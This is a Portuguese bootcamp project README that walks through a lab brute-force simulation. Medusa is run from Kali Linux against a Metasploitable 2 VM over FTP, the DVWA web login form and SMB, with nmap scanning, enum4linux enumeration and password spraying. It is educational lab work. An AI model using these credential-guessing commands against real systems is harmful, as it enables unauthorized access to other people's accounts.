# BootcampCibersegurancaProjetoDIO_1
Entrega de projeto para conclusão do Módulo: Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Nesta simulação foram realizados testes de Brute Force no Kali Linux a partir da utilização do Medusa. Outros tipos de ataques foram estudados como Ataque de Dicionário, Ataque de Permultação, Ataque Híbrido, Password Spraying e Credential Stuffing. Também outras ferramentas além do Medusa como Hydra, Ncrack, John the ripper, Wpscan e Patator.

O ataque com Medusa foi simulado dentro de uma VM com instalação do Kali Linux, em ataque a uma segunda VM contendo Sistema Operacional Metasploitable 2, onde foi criado um Snapshot para salvar as suas configurações iniciais caso algum dos testes realizados afetasse a sua configuração.

1. Inicialmente, na VM com Metasploitable 2 foi utilizado o comando a seguir para identificar o seu IP:
     <IP A>

2. Posteriormente, na VM com Kali Linux:
2.2. Para identificar se as VM estão na mesma rede:
     <Ping -c 3 +IPmetasploitable2>

2.3. Para identificar os serviços e as versões que ele está rodando em cada uma destas portas:
     <Nmap -sV -p 21,22,80,445,139 +IPmetasploitable2>

2.4. Para tentar acessar o FTP da Metasploitable2 (no entanto ainda não foi possível):
     <FTP +IPmetasploitable2>

2.5. Para criar wordlists de login e senha para testes de Força Bruta:
     <echo -e "user\nmsfadmin\nadmin\nroot" > users.txt>
     <echo -e "123456\password\nqwerty\nmsfadmin" > pass.txt>

2.6. Para realizar combinações de logins e senhas criados nos comandos acima:
     <Medusa -h +IPmetasploitable2 -U users.txt -P pass.txt -M ftp -t 6>

2.7. Com o login e senhas descobertos no comando anterior, foi possível acessar a VM do Metasploitable2 a partir do comando:
     <FTP +IPmetasploitable2>

Além dos testes mencionados referente a acesso do FTP da VM, também foi realizado teste de acesso a um Formulário de Login Web a seguir:
<HTTP://IPmetasploitable2/dvwa/login.php>. Onde ao acessar o F12, NETWORK é possível enxergar tudo que o usuário está enviando e recebendo durante a sua interação com o site, ao tentar acessar e clicar na linha do erro ocorrido POST, e depois REQUEST é possível enxergar a tentativa de login e senhas inseridos para tentar acessar o formulário. Aqui foram novamente criadas wordlists para identificação de usuário e senha, com Medusa, com os seguintes comandos:
1. <echo -e "user\nmsfadmin\nadmin\nroot" > users.txt>
2. <echo -e "123456\password\nqwerty\nmsfadmin" > pass.txt>
3. <Medusa -h +IPmetasploitable2 -U users.txt -P pass.txt -M HTTP \
   -m PAGE: '/DVWA/login.php'\
   -m FORM: 'username=^USER^&password=^PASS^&login=login'\
   -m 'FAIL=Login Failed' -t 6>
4. <Medusa -M HTTP -Q>

Também foi realizado teste de Ataque em Cadeia com Enumeração SMB e Password Spraying:
1. <Enum4linux -A +IPmetasploitable2 | tee enum4_output.txt>
2. <Less enum4_output.txt>
3. <echo -e "user\nmsfadmin\nadmin\nroot" > smb_users.txt>
4. <echo -e "password\n123456\nwelcome123\nmsfadmin" > senhas_spray.txt>
5. <Medusa -h +IPmetasploitable2 -U smb_users.txt -P senhas_spray.txt -M SMBNT -t 2 -T 50>
6. <SMBclient -L //+IPmetasploitable2 -U msfadmin>

.<img width="1366" height="768" alt="Captura de tela 2026-12-07 063000" src="https://github.com/user-attachments/assets/18ea154f-adfc-4743-afa7-1e3c0069f4d0" />
<img width="1366" height="768" alt="Captura de tela 2026-12-07 062437" src="https://github.com/user-attachments/assets/bd76f173-4939-4f65-be6a-5084a9771b7e" />
<img width="1366" height="768" alt="Captura de tela 2026-12-07 055612" src="https://github.com/user-attachments/assets/592ef394-b767-4959-8a24-0de1d4f0da79" />
<img width="1366" height="768" alt="Captura de tela 2026-12-05 090059" src="https://github.com/user-attachments/assets/97cdea6d-c08e-4ff6-a363-445b0df2f20e" />
<img width="1365" height="767" alt="Captura de tela 2026-12-04 063950" src="https://github.com/user-attachments/assets/5e3813dd-ba35-4173-bd5c-8da50a391f32" />
<img width="1365" height="710" alt="Captura de tela 2026-12-04 062730" src="https://github.com/user-attachments/assets/7c49e4e0-79d0-4e80-98c8-547768b19520" />
<img width="1365" height="767" alt="Captura de tela 2026-12-04 055934" src="https://github.com/user-attachments/assets/88b8d7c5-8e96-48e2-af7b-dbce8d7558b9" />
